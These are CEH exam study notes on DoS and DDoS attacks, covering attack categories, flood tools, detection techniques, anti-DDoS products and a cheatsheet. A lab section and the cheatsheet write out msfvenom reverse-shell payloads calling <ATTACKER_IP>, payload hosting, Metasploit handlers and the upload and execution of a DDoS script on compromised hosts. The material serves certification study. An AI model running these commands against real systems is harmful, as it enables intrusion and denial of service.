---
tags:
  - CEH-v13
  - denial-of-service
  - DDoS
  - DoS
  - LOIC
  - msfvenom
  - metasploit
  - botnet
  - network-attacks
  - flood-attacks
  - anti-ddos
  - MITRE-T1498
  - MITRE-T1499
aliases:
  - CEH Module 10 DoS DDoS
  - Denial of Service Attacks
date: 2026-06-24
---

# Denial-of-Service (DoS) and DDoS Attacks

## Overview

A **Denial-of-Service (DoS)** attack attempts to make a machine or network resource unavailable to legitimate users by exhausting its resources — not to steal data, but to disrupt availability. A **Distributed DoS (DDoS)** scales this across multiple compromised machines (a **botnet**) simultaneously.

**Primary targets:** Bandwidth and/or connectivity.
- **Bandwidth attacks** — overflow the network with high-volume traffic, starving legitimate users
- **Connectivity attacks** — flood a host with connection requests, exhausting OS resources

> [!important] CEH Exam Distinction
> DoS goal = **availability disruption only**, NOT data theft, NOT unauthorized access. If an attack combines access + disruption, it is not purely DoS.

---

## DoS/DDoS Attack Vector Categories

CEH classifies DDoS attack vectors into three categories — this taxonomy is heavily tested.

### Volumetric Attacks
Exhaust the **bandwidth** of the target network or service.

| Technique | Description |
|---|---|
| **UDP Flood** | Bombards random ports with UDP packets; target wastes resources responding with ICMP "Destination Unreachable" |
| **ICMP Flood** | Overwhelms host with ICMP Echo Requests (Ping Flood) |
| **Ping of Death (PoD)** | Sends oversized ICMP packets (>65,535 bytes) causing buffer overflow on vulnerable systems |
| **Smurf Attack** | Spoofs victim IP as source, sends ICMP broadcast to amplifier networks; all hosts reply to victim |
| **Pulse Wave** | Sends periodic bursts rather than sustained floods — evades threshold-based detection |
| **Zero-Day** | Exploits previously unknown vulnerabilities in the network stack |

### Protocol Attacks
Exhaust **connection state resources** in network infrastructure (firewalls, load balancers, servers).

| Technique | Description |
|---|---|
| **SYN Flood** | Sends massive SYN packets with spoofed IPs; server allocates half-open connections, exhausting TCP state tables |
| **Fragmentation Attack** | Sends fragmented IP packets that overwhelm reassembly buffers |
| **Spoofed Session Flood** | Forges complete-looking TCP sessions to exhaust per-connection state |
| **ACK Flood** | Floods with ACK packets; firewall must check state table for each, causing exhaustion |

> [!important] Exam Tip — SYN Flood Mechanics
> SYN flood exploits the **TCP three-way handshake**: attacker sends SYN (spoofed IP) → server sends SYN-ACK → ACK never arrives → server holds **half-open connection** in memory until timeout. Flooding creates thousands of these.

### Application Layer Attacks
Exhaust **application resources** rather than bandwidth or connection tables.

| Technique | Description |
|---|---|
| **HTTP GET/POST Attack** | Floods web server with seemingly legitimate HTTP requests |
| **Slowloris** | Opens many partial HTTP connections and keeps them alive by slowly sending headers — starves the thread pool without high bandwidth |
| **UDP Application Layer Flood** | Floods UDP-based application services (DNS, SNMP, TFTP, NTP) |
| **DDoS Extortion** | Threat actor demands ransom under threat of launching/continuing DDoS |

> [!important] Exam Tip — Slowloris Distinction
> **Slowloris** is low-bandwidth and low-volume — it sends **incomplete HTTP headers** slowly to keep connections open. It bypasses volumetric detection because traffic is minimal. It targets **thread-limited servers** (Apache), not hardware-limited ones (nginx is resistant).

---

## DoS/DDoS Attack Tools

### ISB (I'm So Bored)
Windows-based network stress-testing utility for executing various flood attacks.

**Supported attack types:**
- HTTP Flood
- **UDP Flood**
- **TCP Flood**
- TCP Port Scan
- ICMP Flood
- Slowloris

**Additional recon capabilities:** WHOIS, NS, TRACEROUTE, BROWSER, PING

**Key parameters for TCP Flood:**
- `URL` — Target IP address
- `Port` — Target port (e.g., 80)
- `Interval` — Packet send interval (ms)
- `Buffer` — Packet buffer size (bytes)
- `Threads` — Number of concurrent attack threads

---

### UltraDDOS-v2
Simple Windows command-prompt based DDoS tool.

**Key parameters:**
- Target IP/hostname
- Target port (default: 80)
- Number of packets to send
- Number of threads

> [!note] Lab Observable Outcome
> Running ISB + UltraDDOS-v2 simultaneously against a target causes **CPU utilization to spike >80%** as observed in Windows Resource Monitor (`resmon`), degrading system performance.

---

### LOIC (Low Orbit Ion Cannon)
Classic open-source DDoS tool — widely referenced in CEH for testing volumetric attacks.

**Configuration parameters:**
- **Target IP** (Lock on button to set)
- **Method** — TCP / UDP / HTTP
- **Threads** — number of attack threads
- **Power slider** — attack intensity

**Key button:** `IMMA CHARGIN MAH LAZER` — initiates the flood attack

> [!warning] Detection Risk
> LOIC does **not** spoof source IPs by default — attacker's real IP is visible in packet captures. It is trivially detected by any firewall or IDS and should never be used outside isolated lab environments.

---

### Metasploit — Botnet DDoS Attack Chain

A realistic DDoS attack uses a **botnet** — multiple compromised machines all directed at one target. Below is the full attack chain using Metasploit + msfvenom.

#### Phase 1: Payload Generation

Generate a **reverse TCP Meterpreter payload** for each target machine:

```bash
# Windows 11 (port 6969)
msfvenom -p windows/meterpreter/reverse_tcp lhost=<ATTACKER_IP> lport=6969 -f exe > exploit1.exe

# Windows Server 2019 (port 9999)
msfvenom -p windows/meterpreter/reverse_tcp lhost=<ATTACKER_IP> lport=9999 -f exe > exploit2.exe

# Windows Server 2022 (port 5555)
msfvenom -p windows/meterpreter/reverse_tcp lhost=<ATTACKER_IP> lport=5555 -f exe > exploit3.exe
```

#### Phase 2: Payload Distribution via Apache

```bash
# Create and configure web-accessible share directory
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share/
chown -R www-data:www-data /var/www/html/share/

# Copy payloads to the share
cp exploit1.exe exploit2.exe exploit3.exe /var/www/html/share/

# Start Apache web server
service apache2 start
```

Victim machines browse to `http://<ATTACKER_IP>/share` and execute the payloads.

#### Phase 3: Launch Multi-Handlers (One Per Target)

```bash
# Terminal 1 — handler for exploit1.exe (Windows 11, port 6969)
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost <ATTACKER_IP>; set lport 6969; run"

# Terminal 2 — handler for exploit2.exe (port 9999)
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost <ATTACKER_IP>; set lport 9999; run"

# Terminal 3 — handler for exploit3.exe (port 5555)
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost <ATTACKER_IP>; set lport 5555; run"
```

When each victim executes their payload, a Meterpreter session opens on the corresponding handler.

#### Phase 4: Deploy and Execute DDoS Script

In each active Meterpreter session — upload the DDoS script to the compromised host, then spawn a shell to execute it:

```bash
# In Meterpreter session
upload /home/attacker/Downloads/eagle-dos.py

# Drop to Windows shell
shell

# Execute the DDoS script (prompts for target IP)
python eagle-dos.py
```

Provide the victim's IP when prompted. Repeat across **all three** botnet nodes.

> [!important] Botnet Attack Architecture
> Attacker → C2 (Metasploit multi/handler) → Bots (compromised Windows machines) → Target (flooding)
> Traffic appears to originate from the bot IPs (10.10.1.11, 10.10.1.19, 10.10.1.22), NOT the attacker's IP.

---

## DDoS Botnet Traffic Detection with Wireshark

On the victim machine, monitor with Wireshark to confirm DDoS traffic:

```bash
sudo -E wireshark
```

- Select the interface receiving the attack (e.g., **`eth0`** on Linux/Ubuntu)
- Look for high-rate packet flows from **multiple source IPs** (the botnet nodes)
- Corroborate with **System Monitor** — memory/CPU near 100% confirms impact

**Wireshark indicators of DDoS:**
- Same destination port targeted from multiple source IPs
- Abnormally high packet rates in a short time window
- Repeated identical packet payloads from bot nodes

---

## DoS/DDoS Detection Techniques

CEH defines three algorithmic detection technique categories:

| Technique | Mechanism |
|---|---|
| **Activity Profiling** | Baselines the **average packet rate** for a network flow (consecutive packets with similar headers); flags deviations |
| **Sequential Change-point Detection** | Filters traffic by IP/port/protocol; plots **traffic flow rate over time** in a graph; detects sudden changes |
| **Wavelet-based Signal Analysis** | Analyzes network traffic as **spectral (frequency) components**; anomalous spectral energy = attack |

---

## Anti DDoS Guardian — Protection Tool

**Anti DDoS Guardian** provides real-time DoS/DDoS detection and mitigation. Applicable to: IIS, Apache, game servers, mail servers, FTP, VoIP/SIP, Camfrog servers.

### Capabilities

**Monitoring:**
- Displays all incoming/outgoing packets in real-time
- Shows: local address, remote address, network flow details

**Limiting / Rate Control:**
- Network flow count
- Client bandwidth
- Concurrent TCP connection count
- TCP connection rate
- UDP bandwidth, connection rate, and packet rate

### Key Response Actions

| Action | Effect |
|---|---|
| **Block IP** | Immediately blocks all traffic from the offending IP; session turns **red** in Action Taken column |
| **Allow IP** | Whitelists an IP (prevents false positive blocks) |
| **Stop Listing** | Pauses real-time capture display |
| **Clear** | Clears the display |

> [!important] Exam Answer
> To **stop an ongoing DoS attack** in Anti DDoS Guardian → use the **Block IP** option. The blocked session appears **red** in the Action Taken column.

---

## Additional DDoS Protection Solutions

| Tool / Service | Type | URL |
|---|---|---|
| **Anti DDoS Guardian** | Host-based protection agent | Windows tool |
| **DOSarrest** | Cloud DDoS protection service | dosarrest.com |
| **DDoS-GUARD** | Cloud scrubbing service | ddos-guard.net |
| **Radware DefensePro X** | Hardware/hybrid appliance | radware.com |
| **F5 DDoS Attack Protection** | Application delivery + mitigation | f5.com |

---

## MITRE ATT&CK Mapping

| Technique ID | Name | Relevance |
|---|---|---|
| **T1498** | Network Denial of Service | Volumetric + Protocol attacks (SYN Flood, UDP Flood, ICMP Flood) |
| **T1498.001** | Direct Network Flood | ISB, UltraDDOS-v2, LOIC direct flood |
| **T1498.002** | Reflection Amplification | Smurf attack (ICMP broadcast reflection) |
| **T1499** | Endpoint Denial of Service | Application layer attacks (Slowloris, HTTP Flood) |
| **T1499.001** | OS Exhaustion Flood | SYN flood, fragmentation attacks |
| **T1587.001** | Develop Capabilities: Malware | msfvenom payload generation for botnet |
| **T1584** | Compromise Infrastructure | Botnet node compromise via Meterpreter |

---

## Exam Cheatsheet

### Attack Category Classification

| Category | Target | Example Techniques |
|---|---|---|
| **Volumetric** | Network bandwidth | UDP Flood, ICMP Flood, PoD, Smurf, Pulse Wave |
| **Protocol** | Connection state tables | SYN Flood, Fragmentation, ACK Flood, Spoofed Session |
| **Application Layer** | Application resources | HTTP GET/POST, Slowloris, UDP App Layer Flood |

### Key Tools

| Tool | Platform | Type | Key Parameter |
|---|---|---|---|
| **ISB** | Windows | Flood (TCP/UDP/HTTP/ICMP/Slowloris) | Threads, Buffer, Interval |
| **UltraDDOS-v2** | Windows | Packet flood | Packet count, Thread count |
| **LOIC** | Windows | UDP/TCP/HTTP flood | Method, Threads, Power slider |
| **msfvenom** | Linux | Payload generator | `-p`, `lhost`, `lport`, `-f` |
| **Anti DDoS Guardian** | Windows | Detection + mitigation | Block IP, rate limiting |

### Critical Command Syntax

| Command | Purpose |
|---|---|
| `msfvenom -p windows/meterpreter/reverse_tcp lhost=X lport=Y -f exe > exploit.exe` | Generate Windows reverse shell payload |
| `msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost X; set lport Y; run"` | One-liner multi-handler launch |
| `upload /path/to/file` | Meterpreter: upload file to compromised host |
| `shell` | Meterpreter: drop to native OS shell |
| `python eagle-dos.py` | Execute DDoS script on compromised host |
| `service apache2 start` | Start Apache to host payload files |
| `sudo -E wireshark` | Launch Wireshark preserving env vars |

### Detection Technique Summary

| Technique | Mechanism | Key Concept |
|---|---|---|
| **Activity Profiling** | Average packet rate per flow | Deviation from baseline = attack |
| **Sequential Change-point Detection** | Traffic flow rate graph by IP/port/protocol | Sudden graph spike = attack |
| **Wavelet-based Signal Analysis** | Spectral (frequency) decomposition | Anomalous spectral energy = attack |

### Anti DDoS Guardian — Key Facts

- Monitors incoming/outgoing packets in **real-time**
- Can limit: TCP connections, TCP rate, UDP bandwidth/rate/packets, client bandwidth
- **Block IP** → marks session **red** in Action Taken column
- Protects: IIS, Apache, game servers, mail, FTP, VoIP/SIP

### High-Yield Exam Distinctions

| Concept | Key Distinction |
|---|---|
| DoS vs DDoS | DoS = single source; DDoS = multiple distributed sources (botnet) |
| SYN Flood mechanism | Half-open TCP connections exhaust the server's state table |
| Ping of Death | ICMP packet size **>65,535 bytes** → buffer overflow |
| Smurf Attack | ICMP broadcast + **IP spoofing** = amplification via reflectors |
| Slowloris | **Low bandwidth**, incomplete HTTP headers, targets thread-limited servers |
| Pulse Wave | **Periodic bursts** — designed to evade threshold-based detection |
| Botnet DDoS | Attacker IP is **hidden** behind bot IPs; traffic appears from multiple sources |
| LOIC default behavior | Does **NOT** spoof source IP — attacker is visible in pcap |
